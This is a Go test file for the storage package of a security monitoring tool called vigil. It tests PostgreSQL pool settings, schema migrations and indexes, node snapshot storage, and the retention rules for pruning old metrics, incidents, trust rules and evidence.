package store

import (
	"context"
	"database/sql"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"vigil/internal/core"
)

func TestParsePoolConfigTuning(t *testing.T) {
	cfg, err := parsePoolConfig("postgres://vigil:secret@127.0.0.1:5432/vigil?sslmode=disable", 12)
	if err != nil {
		t.Fatalf("parsePoolConfig: %v", err)
	}
	if cfg.MaxConns != 12 {
		t.Fatalf("MaxConns = %d, want 12", cfg.MaxConns)
	}
	if cfg.MaxConnLifetime != 30*time.Minute {
		t.Fatalf("MaxConnLifetime = %v, want 30m", cfg.MaxConnLifetime)
	}
	if cfg.MaxConnLifetimeJitter != 5*time.Minute {
		t.Fatalf("MaxConnLifetimeJitter = %v, want 5m", cfg.MaxConnLifetimeJitter)
	}
	if cfg.MaxConnIdleTime != 5*time.Minute {
		t.Fatalf("MaxConnIdleTime = %v, want 5m", cfg.MaxConnIdleTime)
	}
	if cfg.HealthCheckPeriod != time.Minute {
		t.Fatalf("HealthCheckPeriod = %v, want 1m", cfg.HealthCheckPeriod)
	}
	if cfg.ConnConfig.ConnectTimeout != 10*time.Second {
		t.Fatalf("ConnectTimeout = %v, want 10s", cfg.ConnConfig.ConnectTimeout)
	}
	if got := cfg.ConnConfig.RuntimeParams["statement_timeout"]; got != "15000" {
		t.Fatalf("statement_timeout = %q, want 15000", got)
	}

	// Explicit statement_timeout and connect_timeout in DSN must be honored.
	cfgCustom, err := parsePoolConfig("postgres://vigil:secret@127.0.0.1:5432/vigil?sslmode=disable&connect_timeout=3&statement_timeout=45000", 8)
	if err != nil {
		t.Fatalf("parsePoolConfig custom: %v", err)
	}
	if cfgCustom.ConnConfig.ConnectTimeout != 3*time.Second {
		t.Fatalf("custom ConnectTimeout = %v, want 3s", cfgCustom.ConnConfig.ConnectTimeout)
	}
	if got := cfgCustom.ConnConfig.RuntimeParams["statement_timeout"]; got != "45000" {
		t.Fatalf("custom statement_timeout = %q, want 45000", got)
	}
}

func TestMigrationV3IncludesTruncateTriggerSnapshotTableAndIndexes(t *testing.T) {
	if latestSchemaVersion != 10 || LatestSchemaVersion() != 10 {
		t.Fatalf("latestSchemaVersion = %d (LatestSchemaVersion=%d), want 10", latestSchemaVersion, LatestSchemaVersion())
	}
	if migrationDisableTimeoutSQL != "SET LOCAL statement_timeout = '0'" {
		t.Fatalf("migrationDisableTimeoutSQL = %q, want SET LOCAL statement_timeout = '0'", migrationDisableTimeoutSQL)
	}
	if migrationLockTimeoutSQL != "SET LOCAL lock_timeout = '5s'" {
		t.Fatalf("migrationLockTimeoutSQL = %q, want SET LOCAL lock_timeout = '5s'", migrationLockTimeoutSQL)
	}
	if len(sqliteSchemaMigrations) != len(schemaMigrations) {
		t.Fatalf("SQLite migrations count = %d, PG migrations count = %d (must stay in lockstep)", len(sqliteSchemaMigrations), len(schemaMigrations))
	}
	for i := range schemaMigrations {
		if sqliteSchemaMigrations[i].version != schemaMigrations[i].version {
			t.Fatalf("migration index %d version mismatch: sqlite=%d pg=%d", i, sqliteSchemaMigrations[i].version, schemaMigrations[i].version)
		}
	}

	var foundV3, foundV4, foundV5, foundV6, foundV7, foundV8, foundV9, foundV10 bool
	var joinedV3, joinedV4, joinedV5, joinedV6, joinedV7, joinedV8, joinedV9, joinedV10 string
	for _, m := range schemaMigrations {
		switch m.version {
		case 3:
			foundV3 = true
			joinedV3 = strings.Join(m.stmts, "\n")
		case 4:
			foundV4 = true
			joinedV4 = strings.Join(m.stmts, "\n")
		case 5:
			foundV5 = true
			joinedV5 = strings.Join(m.stmts, "\n")
		case 6:
			foundV6 = true
			joinedV6 = strings.Join(m.stmts, "\n")
		case 7:
			foundV7 = true
			joinedV7 = strings.Join(m.stmts, "\n")
		case 8:
			foundV8 = true
			joinedV8 = strings.Join(m.stmts, "\n")
		case 9:
			foundV9 = true
			joinedV9 = strings.Join(m.stmts, "\n")
		case 10:
			foundV10 = true
			joinedV10 = strings.Join(m.stmts, "\n")
		}
	}
	if !foundV3 {
		t.Fatal("migration v3 missing from schemaMigrations")
	}
	for _, needle := range []string{
		"trg_event_chain_no_truncate",
		"BEFORE TRUNCATE ON event_chain",
		"CREATE TABLE IF NOT EXISTS node_snapshots",
		"services_json JSONB",
		"ports_json JSONB",
		"idx_metrics_ts",
		"idx_agent_steps_ts",
		"idx_llm_usage_day",
		"idx_incidents_status_updated",
	} {
		if !strings.Contains(joinedV3, needle) {
			t.Errorf("migration v3 missing %q", needle)
		}
	}
	if !foundV4 {
		t.Fatal("migration v4 missing from schemaMigrations")
	}
	if !strings.Contains(joinedV4, "idx_evidence_created_at") || !strings.Contains(joinedV4, "ON evidence (created_at)") {
		t.Errorf("migration v4 missing idx_evidence_created_at on evidence(created_at): %s", joinedV4)
	}
	if !foundV5 {
		t.Fatal("migration v5 missing from schemaMigrations")
	}
	if !strings.Contains(joinedV5, "idx_trust_rules_expires_at") || !strings.Contains(joinedV5, "ON trust_rules (expires_at)") {
		t.Errorf("migration v5 missing idx_trust_rules_expires_at: %s", joinedV5)
	}
	if !foundV6 {
		t.Fatal("migration v6 missing from schemaMigrations")
	}
	if !strings.Contains(joinedV6, "idx_metrics_node_ts_id") || !strings.Contains(joinedV6, "ON metrics_history (node_id, ts DESC, id DESC)") {
		t.Errorf("migration v6 missing idx_metrics_node_ts_id on metrics_history (node_id, ts DESC, id DESC): %s", joinedV6)
	}
	if !foundV7 {
		t.Fatal("migration v7 missing from schemaMigrations")
	}
	if !strings.Contains(joinedV7, "DROP INDEX IF EXISTS idx_metrics_node_ts") {
		t.Errorf("migration v7 missing DROP INDEX IF EXISTS idx_metrics_node_ts: %s", joinedV7)
	}
	if !foundV8 {
		t.Fatal("migration v8 missing from schemaMigrations")
	}
	for _, needle := range []string{
		"idx_vulns_status_updated",
		"DELETE FROM vulns",
		"cvss = 0 AND NOT kev AND summary = ''",
		"vuln:%:summary:%",
		"heartbeat_timeout:",
	} {
		if !strings.Contains(joinedV8, needle) {
			t.Errorf("migration v8 missing %q", needle)
		}
	}
	if !foundV9 {
		t.Fatal("migration v9 missing from schemaMigrations")
	}
	for _, needle := range []string{
		"planned_actions_json",
		"pending_binary_sha256",
		"pending_binary_until",
		"idx_audit_actions_created_at",
		"idx_incidents_node_created",
		"idx_vulns_node_status_rank",
		"text_pattern_ops",
	} {
		if !strings.Contains(joinedV9, needle) {
			t.Errorf("migration v9 missing %q", needle)
		}
	}
	if !foundV10 {
		t.Fatal("migration v10 missing from schemaMigrations")
	}
	for _, needle := range []string{
		"ALTER TABLE node_snapshots ADD COLUMN IF NOT EXISTS cron_jobs_json JSONB NOT NULL DEFAULT '[]'::jsonb",
	} {
		if !strings.Contains(joinedV10, needle) {
			t.Errorf("migration v10 missing %q", needle)
		}
	}

	// Verify LatestMetricsAllNodes PG query uses LATERAL loose index scan instead of DISTINCT ON.
	if !strings.Contains(pgLatestMetricsAllNodesSQL, "LATERAL") || strings.Contains(pgLatestMetricsAllNodesSQL, "DISTINCT ON") {
		t.Errorf("pgLatestMetricsAllNodesSQL must use LATERAL instead of full-table DISTINCT ON scan: %s", pgLatestMetricsAllNodesSQL)
	}

	// Ensure migrate() executes SET LOCAL statement_timeout = '0' BEFORE pg_advisory_xact_lock
	// and enforces lock_timeout + fresh rollback context.
	migSrc, err := os.ReadFile("migrations.go")
	if err != nil {
		t.Fatalf("read migrations.go: %v", err)
	}
	fnIdx := strings.Index(string(migSrc), "func (s *PostgresStore) migrate(")
	if fnIdx < 0 {
		t.Fatal("migrate function not found in migrations.go")
	}
	fnBody := string(migSrc)[fnIdx:]
	timeoutPos := strings.Index(fnBody, "migrationDisableTimeoutSQL")
	lockPos := strings.Index(fnBody, "pg_advisory_xact_lock")
	if timeoutPos < 0 || lockPos < 0 || timeoutPos > lockPos {
		t.Fatalf("expected migrationDisableTimeoutSQL before pg_advisory_xact_lock in migrate(); timeoutPos=%d lockPos=%d", timeoutPos, lockPos)
	}
	if !strings.Contains(fnBody, "migrationLockTimeoutSQL") {
		t.Fatal("expected migrationLockTimeoutSQL in PostgresStore.migrate")
	}
	if !strings.Contains(fnBody, "rollbackPGXTx") {
		t.Fatal("expected fresh-context rollbackPGXTx in PostgresStore.migrate")
	}
}

func TestPostgresMigrationStatementTimeoutAndIndexes(t *testing.T) {
	dsn := testPostgresDSN()
	if dsn == "" {
		t.Skip("VIGIL_TEST_POSTGRES_DSN / VIGIL_TEST_PG_DSN not set; skipping live PostgreSQL migration statement_timeout test")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	st, err := Open(ctx, dsn, 4)
	if err != nil {
		t.Fatalf("Open postgres: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	// Pool connections must still have runtime statement_timeout (15s by default) outside migrations.
	var outerTimeout string
	if err := st.pool.QueryRow(ctx, `SHOW statement_timeout`).Scan(&outerTimeout); err != nil {
		t.Fatalf("SHOW statement_timeout: %v", err)
	}
	if outerTimeout == "0" {
		t.Fatalf("expected non-zero runtime statement_timeout outside migration tx, got %q", outerTimeout)
	}

	// Inside a transaction, executing migrationDisableTimeoutSQL must set local statement_timeout to 0
	// without leaking to subsequent queries after COMMIT.
	tx, err := st.pool.Begin(ctx)
	if err != nil {
		t.Fatalf("begin tx: %v", err)
	}
	defer func() { rollbackPGXTx(tx) }()
	if _, err := tx.Exec(ctx, migrationDisableTimeoutSQL); err != nil {
		t.Fatalf("exec migrationDisableTimeoutSQL: %v", err)
	}
	var innerTimeout string
	if err := tx.QueryRow(ctx, `SHOW statement_timeout`).Scan(&innerTimeout); err != nil {
		t.Fatalf("SHOW statement_timeout in tx: %v", err)
	}
	if innerTimeout != "0" {
		t.Fatalf("expected statement_timeout=0 inside migration tx, got %q", innerTimeout)
	}
	if err := tx.Commit(ctx); err != nil {
		t.Fatalf("commit tx: %v", err)
	}

	for _, wantIdx := range []struct {
		table string
		name  string
	}{
		{table: "trust_rules", name: "idx_trust_rules_expires_at"},
		{table: "metrics_history", name: "idx_metrics_node_ts_id"},
		{table: "audit_actions", name: "idx_audit_actions_created_at"},
		{table: "incidents", name: "idx_incidents_node_created"},
		{table: "vulns", name: "idx_vulns_node_status_rank"},
	} {
		var idxCount int
		if err := st.pool.QueryRow(ctx,
			`SELECT COUNT(*) FROM pg_indexes WHERE tablename = $1 AND indexname = $2`,
			wantIdx.table, wantIdx.name,
		).Scan(&idxCount); err != nil || idxCount != 1 {
			t.Fatalf("expected %s on %s in pg_indexes, count=%d err=%v", wantIdx.name, wantIdx.table, idxCount, err)
		}
	}

	var legacyIdxCount int
	if err := st.pool.QueryRow(ctx,
		`SELECT COUNT(*) FROM pg_indexes WHERE tablename = 'metrics_history' AND indexname = 'idx_metrics_node_ts'`,
	).Scan(&legacyIdxCount); err != nil || legacyIdxCount != 0 {
		t.Fatalf("expected superseded idx_metrics_node_ts to be dropped by v7 migration, count=%d err=%v", legacyIdxCount, err)
	}
}

func TestMemoryStoreSnapshotsAndRetention(t *testing.T) {
	st := NewMemoryStore()
	t.Cleanup(func() { _ = st.Close() })
	runSnapshotAndRetentionTests(t, st)
}

func TestPostgresStoreSnapshotsAndRetention(t *testing.T) {
	dsn := testPostgresDSN()
	if dsn == "" {
		t.Skip("VIGIL_TEST_POSTGRES_DSN / VIGIL_TEST_PG_DSN not set; skipping live PostgreSQL snapshot/retention tests")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
	defer cancel()

	st, err := Open(ctx, dsn, 4)
	if err != nil {
		t.Fatalf("Open postgres: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	if _, err := st.pool.Exec(ctx, `ALTER TABLE event_chain DISABLE TRIGGER trg_event_chain_no_truncate`); err != nil {
		t.Fatalf("disable truncate trigger: %v", err)
	}
	_, err = st.pool.Exec(ctx, `
		TRUNCATE TABLE
			incidents, agent_steps, audit_actions, trust_rules,
			baselines, vulns, nodes, node_snapshots, event_chain, llm_usage,
			evidence, metrics_history
		RESTART IDENTITY
	`)
	_, enableErr := st.pool.Exec(ctx, `ALTER TABLE event_chain ENABLE TRIGGER trg_event_chain_no_truncate`)
	if enableErr != nil {
		t.Fatalf("re-enable truncate trigger: %v", enableErr)
	}
	if err != nil {
		t.Fatalf("truncate tables: %v", err)
	}

	runSnapshotAndRetentionTests(t, st)
}

func runSnapshotAndRetentionTests(t *testing.T, st core.Store) {
	t.Helper()
	ctx := context.Background()

	t.Run("node_snapshots_roundtrip_and_isolation", func(t *testing.T) {
		if _, err := st.GetNodeSnapshot(ctx, "missing-node"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("expected ErrNotFound for missing snapshot, got %v", err)
		}
		if err := st.SaveNodeSnapshot(ctx, nil); err == nil {
			t.Fatal("expected error for nil snapshot")
		}
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{NodeID: "  "}); err == nil {
			t.Fatal("expected error for blank node_id")
		}

		collected := time.Now().UTC().Truncate(time.Second)
		orig := &core.NodeSnapshot{
			NodeID: "edge-1",
			Services: []core.ServiceStatus{
				{Name: "nginx.service", Kind: core.ServiceKindSystemd, State: "active", SubState: "running", Active: true, Healthy: true},
			},
			Ports: []core.PortExposure{
				{Proto: "tcp", LocalAddr: "0.0.0.0", Port: 443, PID: 1234, ProcessName: "nginx", Public: true, Warnings: []string{"tls-ok"}},
			},
			CollectedAt: collected,
		}
		if err := st.SaveNodeSnapshot(ctx, orig); err != nil {
			t.Fatalf("SaveNodeSnapshot: %v", err)
		}

		// Mutate caller slice after save to ensure isolation.
		orig.Services[0].Name = "mutated"
		orig.Ports[0].Warnings[0] = "mutated"

		got, err := st.GetNodeSnapshot(ctx, "edge-1")
		if err != nil {
			t.Fatalf("GetNodeSnapshot: %v", err)
		}
		if got.NodeID != "edge-1" || len(got.Services) != 1 || got.Services[0].Name != "nginx.service" {
			t.Fatalf("unexpected snapshot services: %+v", got)
		}
		if len(got.Ports) != 1 || got.Ports[0].Port != 443 || len(got.Ports[0].Warnings) != 1 || got.Ports[0].Warnings[0] != "tls-ok" {
			t.Fatalf("unexpected snapshot ports: %+v", got)
		}

		// Upsert replaces existing snapshot cleanly.
		updated := &core.NodeSnapshot{
			NodeID:      "edge-1",
			Services:    []core.ServiceStatus{{Name: "caddy.service", Kind: core.ServiceKindSystemd, State: "active", Active: true}},
			Ports:       nil,
			CollectedAt: collected.Add(time.Minute),
		}
		if err := st.SaveNodeSnapshot(ctx, updated); err != nil {
			t.Fatalf("SaveNodeSnapshot upsert: %v", err)
		}
		got2, err := st.GetNodeSnapshot(ctx, "edge-1")
		if err != nil {
			t.Fatalf("GetNodeSnapshot after upsert: %v", err)
		}
		if len(got2.Services) != 1 || got2.Services[0].Name != "caddy.service" || len(got2.Ports) != 0 {
			t.Fatalf("unexpected updated snapshot: %+v", got2)
		}
	})

	t.Run("prune_old_data_respects_cutoffs_and_never_touches_event_chain", func(t *testing.T) {
		now := time.Now().UTC()
		old30d := now.AddDate(0, 0, -30)
		old100d := now.AddDate(0, 0, -100)
		recent1d := now.AddDate(0, 0, -1)

		// Metrics: 2 old (30d), 1 recent (1d)
		for _, ts := range []time.Time{old30d, old30d.Add(-time.Hour), recent1d} {
			if err := st.SaveMetrics(ctx, &core.SurvivalMetrics{
				NodeID:    "edge-1",
				Timestamp: ts,
				Status:    core.SurvivalOK,
				CPUPct:    12.5,
			}); err != nil {
				t.Fatalf("SaveMetrics: %v", err)
			}
		}

		// Agent steps: 1 old (100d), 1 recent (1d)
		if err := st.SaveAgentStep(ctx, &core.AgentStep{
			ID: "step-old", IncidentID: "inc-old", StepNum: 1, Phase: core.PhaseTriage, CreatedAt: old100d,
		}); err != nil {
			t.Fatalf("SaveAgentStep old: %v", err)
		}
		if err := st.SaveAgentStep(ctx, &core.AgentStep{
			ID: "step-new", IncidentID: "inc-new", StepNum: 1, Phase: core.PhaseTriage, CreatedAt: recent1d,
		}); err != nil {
			t.Fatalf("SaveAgentStep new: %v", err)
		}

		// LLM usage: 1 old (100d), 1 recent (1d)
		if err := st.RecordLLMUsage(ctx, &core.LLMUsage{
			ID: "u-old", Provider: "openrouter", Model: "m1", CostUSD: 0.05, CreatedAt: old100d,
		}); err != nil {
			t.Fatalf("RecordLLMUsage old: %v", err)
		}
		if err := st.RecordLLMUsage(ctx, &core.LLMUsage{
			ID: "u-new", Provider: "openrouter", Model: "m1", CostUSD: 0.02, CreatedAt: recent1d,
		}); err != nil {
			t.Fatalf("RecordLLMUsage new: %v", err)
		}

		// Incidents:
		// - old resolved (pruned)
		// - old ignored (pruned)
		// - old contained (pruned)
		// - old muted (pruned)
		// - old open (MUST NOT be pruned)
		// - old resolving (MUST NOT be pruned)
		// - recent resolved (MUST NOT be pruned)
		// - recent muted (MUST NOT be pruned)
		incCases := []core.Incident{
			{ID: "inc-old-res", NodeID: "edge-1", Source: "s", Title: "old res", Severity: core.SeverityWarn, Status: core.IncidentStatusResolved, CreatedAt: old100d, UpdatedAt: old100d},
			{ID: "inc-old-ign", NodeID: "edge-1", Source: "s", Title: "old ignored", Severity: core.SeverityWarn, Status: core.IncidentStatusIgnored, CreatedAt: old100d, UpdatedAt: old100d},
			{ID: "inc-old-cnt", NodeID: "edge-1", Source: "s", Title: "old cnt", Severity: core.SeverityWarn, Status: core.IncidentStatusContained, CreatedAt: old100d, UpdatedAt: old100d},
			{ID: "inc-old-mut", NodeID: "edge-1", Source: "s", Title: "old muted", Severity: core.SeverityWarn, Status: core.IncidentStatusMuted, CreatedAt: old100d, UpdatedAt: old100d},
			{ID: "inc-old-open", NodeID: "edge-1", Source: "s", Title: "old open", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen, CreatedAt: old100d, UpdatedAt: old100d},
			{ID: "inc-old-rsv", NodeID: "edge-1", Source: "s", Title: "old resolving", Severity: core.SeverityHigh, Status: core.IncidentStatusResolving, CreatedAt: old100d, UpdatedAt: old100d},
			{ID: "inc-new-res", NodeID: "edge-1", Source: "s", Title: "new res", Severity: core.SeverityWarn, Status: core.IncidentStatusResolved, CreatedAt: recent1d, UpdatedAt: recent1d},
			{ID: "inc-new-mut", NodeID: "edge-1", Source: "s", Title: "new muted", Severity: core.SeverityWarn, Status: core.IncidentStatusMuted, CreatedAt: recent1d, UpdatedAt: recent1d},
		}
		for i := range incCases {
			inc := incCases[i]
			if err := st.SaveIncident(ctx, &inc); err != nil {
				t.Fatalf("SaveIncident %s: %v", inc.ID, err)
			}
		}

		// Trust rules:
		// - expired 30d ago (> 7d grace -> pruned)
		// - expired 2d ago (within 7d grace -> kept)
		// - expires in +30d (active -> kept)
		// - no expiry (permanent -> kept)
		expOld := now.AddDate(0, 0, -30)
		expRecent := now.AddDate(0, 0, -2)
		expFuture := now.AddDate(0, 0, 30)
		trustCases := []core.TrustRule{
			{ID: "tr-exp-old", Scope: "ip", MatchExpr: "198.51.100.10", ExpiresAt: &expOld, CreatedAt: old100d},
			{ID: "tr-exp-recent", Scope: "ip", MatchExpr: "198.51.100.11", ExpiresAt: &expRecent, CreatedAt: old30d},
			{ID: "tr-future", Scope: "ip", MatchExpr: "198.51.100.12", ExpiresAt: &expFuture, CreatedAt: recent1d},
			{ID: "tr-perm", Scope: "ip", MatchExpr: "198.51.100.13", ExpiresAt: nil, CreatedAt: old100d},
		}
		for i := range trustCases {
			tr := trustCases[i]
			if err := st.SaveTrustRule(ctx, &tr); err != nil {
				t.Fatalf("SaveTrustRule %s: %v", tr.ID, err)
			}
		}

		// Evidence: old evidence tied to pruned incident is cleaned up; evidence for active incident stays.
		if err := st.SaveEvidence(ctx, &core.EvidenceItem{
			ID: "ev-orphan", IncidentID: "inc-old-res", NodeID: "edge-1", Kind: "log", CreatedAt: old100d,
		}); err != nil {
			t.Fatalf("SaveEvidence orphan: %v", err)
		}
		if err := st.SaveEvidence(ctx, &core.EvidenceItem{
			ID: "ev-live", IncidentID: "inc-old-open", NodeID: "edge-1", Kind: "log", CreatedAt: old100d,
		}); err != nil {
			t.Fatalf("SaveEvidence live: %v", err)
		}

		// Nodes + node_snapshots: enrolled node + local snapshot stay; orphaned snapshot is pruned.
		if err := st.UpsertNode(ctx, &core.NodeInfo{
			ID: "edge-1", Name: "edge-1", Status: core.NodeStatusOnline,
		}); err != nil {
			t.Fatalf("UpsertNode edge-1: %v", err)
		}
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
			NodeID: "local", CollectedAt: now,
		}); err != nil {
			t.Fatalf("SaveNodeSnapshot local: %v", err)
		}
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
			NodeID: "ghost-deleted-node", CollectedAt: old100d,
		}); err != nil {
			t.Fatalf("SaveNodeSnapshot ghost: %v", err)
		}

		// Event chain: very old entry MUST NEVER be pruned.
		if err := st.AppendSignedEvent(ctx, &core.SignedEvent{
			Seq:         1,
			NodeID:      "edge-1",
			EventType:   "heartbeat",
			PrevHash:    "genesis",
			Hash:        "h1",
			Signature:   "sig1",
			PayloadJSON: `{}`,
			TS:          old100d,
		}); err != nil {
			t.Fatalf("AppendSignedEvent: %v", err)
		}

		// Zero policy prunes nothing.
		zeroStats, err := st.PruneOldData(ctx, core.RetentionPolicy{})
		if err != nil {
			t.Fatalf("PruneOldData zero policy: %v", err)
		}
		if zeroStats.Total() != 0 {
			t.Fatalf("expected 0 rows pruned with zero policy, got %+v", zeroStats)
		}
		if _, err := st.GetNodeSnapshot(ctx, "ghost-deleted-node"); err != nil {
			t.Fatalf("zero policy must not prune snapshots: %v", err)
		}
		if _, err := st.GetTrustRule(ctx, "tr-exp-old"); err != nil {
			t.Fatalf("zero policy must not prune expired trust_rules: %v", err)
		}

		// Real retention policy.
		stats, err := st.PruneOldData(ctx, core.RetentionPolicy{
			MetricsDays:           14,
			AgentStepsDays:        30,
			LLMUsageDays:          90,
			ResolvedIncidentsDays: 90,
		})
		if err != nil {
			t.Fatalf("PruneOldData: %v", err)
		}
		if stats.Metrics != 2 {
			t.Errorf("stats.Metrics = %d, want 2", stats.Metrics)
		}
		if stats.AgentSteps != 1 {
			t.Errorf("stats.AgentSteps = %d, want 1", stats.AgentSteps)
		}
		if stats.LLMUsage != 1 {
			t.Errorf("stats.LLMUsage = %d, want 1", stats.LLMUsage)
		}
		if stats.ResolvedIncidents != 4 {
			t.Errorf("stats.ResolvedIncidents = %d, want 4", stats.ResolvedIncidents)
		}
		if stats.ExpiredTrustRules != 1 {
			t.Errorf("stats.ExpiredTrustRules = %d, want 1", stats.ExpiredTrustRules)
		}
		if stats.Total() != 9 {
			t.Errorf("stats.Total() = %d, want 9", stats.Total())
		}

		// Verify remaining rows.
		metrics, err := st.ListMetrics(ctx, "edge-1", time.Time{}, 10)
		if err != nil || len(metrics) != 1 {
			t.Fatalf("expected 1 recent metric remaining, got %d (err=%v)", len(metrics), err)
		}
		stepsOld, err := st.ListAgentSteps(ctx, "inc-old")
		if err != nil || len(stepsOld) != 0 {
			t.Fatalf("expected 0 old steps, got %d (err=%v)", len(stepsOld), err)
		}
		stepsNew, err := st.ListAgentSteps(ctx, "inc-new")
		if err != nil || len(stepsNew) != 1 {
			t.Fatalf("expected 1 new step, got %d (err=%v)", len(stepsNew), err)
		}
		usage, err := st.ListLLMUsage(ctx, "", 10)
		if err != nil || len(usage) != 1 || usage[0].ID != "u-new" {
			t.Fatalf("expected only u-new usage remaining, got %+v (err=%v)", usage, err)
		}
		remainingIncs, err := st.ListIncidents(ctx, core.IncidentFilter{NodeID: "edge-1"})
		if err != nil || len(remainingIncs) != 4 {
			t.Fatalf("expected 4 remaining incidents (old open, old resolving, new resolved, new muted), got %d: %+v (err=%v)", len(remainingIncs), remainingIncs, err)
		}
		if _, err := st.GetIncident(ctx, "inc-old-ign"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("expected old ignored incident to be pruned, got err=%v", err)
		}
		if _, err := st.GetIncident(ctx, "inc-old-mut"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("expected old muted incident to be pruned, got err=%v", err)
		}

		// Expired trust rule past 7d grace must be removed; others must stay.
		if _, err := st.GetTrustRule(ctx, "tr-exp-old"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("expected old expired trust rule to be pruned, got err=%v", err)
		}
		for _, keptID := range []string{"tr-exp-recent", "tr-future", "tr-perm"} {
			if _, err := st.GetTrustRule(ctx, keptID); err != nil {
				t.Fatalf("expected trust rule %s to remain, got err=%v", keptID, err)
			}
		}

		// Orphaned evidence for pruned incident must be removed; live incident evidence must stay.
		if evs, err := st.ListEvidence(ctx, "inc-old-res"); err != nil || len(evs) != 0 {
			t.Fatalf("expected orphan evidence removed, got %+v err=%v", evs, err)
		}
		if evs, err := st.ListEvidence(ctx, "inc-old-open"); err != nil || len(evs) != 1 {
			t.Fatalf("expected live incident evidence retained, got %+v err=%v", evs, err)
		}

		// Orphaned node_snapshot must be pruned; enrolled node and local snapshots must stay.
		if _, err := st.GetNodeSnapshot(ctx, "ghost-deleted-node"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("expected orphaned node_snapshot to be pruned, got err=%v", err)
		}
		if _, err := st.GetNodeSnapshot(ctx, "edge-1"); err != nil {
			t.Fatalf("expected enrolled edge-1 snapshot retained, got err=%v", err)
		}
		if _, err := st.GetNodeSnapshot(ctx, "local"); err != nil {
			t.Fatalf("expected local snapshot retained, got err=%v", err)
		}

		// event_chain MUST remain untouched.
		evs, err := st.ListSignedEvents(ctx, "edge-1", 0, 10)
		if err != nil || len(evs) != 1 || evs[0].Seq != 1 {
			t.Fatalf("event_chain must never be pruned: got %+v err=%v", evs, err)
		}
	})
}

func TestPostgresBatchedPruneSQLInvariants(t *testing.T) {
	pgQueries := map[string]string{
		"metrics":     pruneMetricsBatchSQL,
		"steps":       pruneAgentStepsBatchSQL,
		"usage":       pruneLLMUsageBatchSQL,
		"incidents":   pruneIncidentsBatchSQL,
		"evidence":    pruneOrphanEvidenceBatchSQL,
		"snapshots":   pruneOrphanSnapshotsBatchSQL,
		"trust_rules": pruneExpiredTrustRulesBatchSQL,
		"vulns":       pruneFixedVulnsBatchSQL,
		"actions":     pruneTerminalActionsBatchSQL,
		"ddos":        resolveStaleDDOSIncidentsBatchSQL,
	}
	for name, q := range pgQueries {
		if !strings.Contains(q, "ctid IN (") || !strings.Contains(q, "LIMIT 1000") {
			t.Errorf("pg %s prune SQL must use batched ctid LIMIT 1000 delete/update: %s", name, q)
		}
	}
	sqliteQueries := map[string]string{
		"metrics":     sqlitePruneMetricsBatchSQL,
		"steps":       sqlitePruneAgentStepsBatchSQL,
		"usage":       sqlitePruneLLMUsageBatchSQL,
		"incidents":   sqlitePruneIncidentsBatchSQL,
		"evidence":    sqlitePruneOrphanEvidenceBatchSQL,
		"snapshots":   sqlitePruneOrphanSnapshotsBatchSQL,
		"trust_rules": sqlitePruneExpiredTrustRulesBatchSQL,
		"vulns":       sqlitePruneFixedVulnsBatchSQL,
		"actions":     sqlitePruneTerminalActionsBatchSQL,
		"ddos":        sqliteResolveStaleDDOSIncidentsBatchSQL,
	}
	for name, q := range sqliteQueries {
		if !strings.Contains(q, "rowid IN (") || !strings.Contains(q, "LIMIT 1000") {
			t.Errorf("sqlite %s prune SQL must use batched rowid LIMIT 1000 delete/update: %s", name, q)
		}
	}
	if !strings.Contains(pruneIncidentsBatchSQL, "'ignored'") || !strings.Contains(pruneIncidentsBatchSQL, "'muted'") {
		t.Errorf("incidents prune SQL must include 'ignored' and 'muted': %s", pruneIncidentsBatchSQL)
	}
	if strings.Contains(pruneIncidentsBatchSQL, "false_positive") {
		t.Errorf("incidents prune SQL must not reference non-existent 'false_positive': %s", pruneIncidentsBatchSQL)
	}
	if !strings.Contains(pruneOrphanEvidenceBatchSQL, "e.incident_id = ''") {
		t.Errorf("orphan evidence prune SQL must also prune detached incident_id = '' rows: %s", pruneOrphanEvidenceBatchSQL)
	}
	if !strings.Contains(pruneOrphanSnapshotsBatchSQL, "NOT EXISTS") || !strings.Contains(pruneOrphanSnapshotsBatchSQL, "'local'") {
		t.Errorf("orphan snapshots prune SQL must check NOT EXISTS against nodes and preserve 'local': %s", pruneOrphanSnapshotsBatchSQL)
	}
	if !strings.Contains(pruneExpiredTrustRulesBatchSQL, "expires_at IS NOT NULL") || !strings.Contains(pruneExpiredTrustRulesBatchSQL, "expires_at < $1") {
		t.Errorf("trust_rules prune SQL must filter expires_at IS NOT NULL AND expires_at < $1: %s", pruneExpiredTrustRulesBatchSQL)
	}
	if !strings.Contains(pruneIncidentsBatchSQL, "log_tampering:%") ||
		!strings.Contains(pruneIncidentsBatchSQL, "binary_sha256%") ||
		!strings.Contains(pruneIncidentsBatchSQL, "node_identity_tampered:%") ||
		!strings.Contains(pruneIncidentsBatchSQL, "n.status = 'tampered'") {
		t.Errorf("incidents prune SQL must preserve tamper incidents while node is tampered: %s", pruneIncidentsBatchSQL)
	}
	if !strings.Contains(pruneFixedVulnsBatchSQL, "'accepted'") || strings.Contains(pruneFixedVulnsBatchSQL, "'quarantined'") {
		t.Errorf("vulns prune SQL must prune stale accepted vulns only and NEVER quarantined vulns: %s", pruneFixedVulnsBatchSQL)
	}
	if !strings.Contains(pruneFixedVulnsBatchSQL, "trust_rules") || !strings.Contains(sqlitePruneFixedVulnsBatchSQL, "trust_rules") {
		t.Errorf("vulns prune SQL must respect unexpired trust_rules for accepted vulns: pg=%s sqlite=%s", pruneFixedVulnsBatchSQL, sqlitePruneFixedVulnsBatchSQL)
	}
	if !strings.Contains(pruneTerminalActionsBatchSQL, "'confirmed'") || strings.Contains(pruneTerminalActionsBatchSQL, "'applied'") {
		t.Errorf("audit_actions prune SQL must prune terminal statuses only (never applied): %s", pruneTerminalActionsBatchSQL)
	}
}

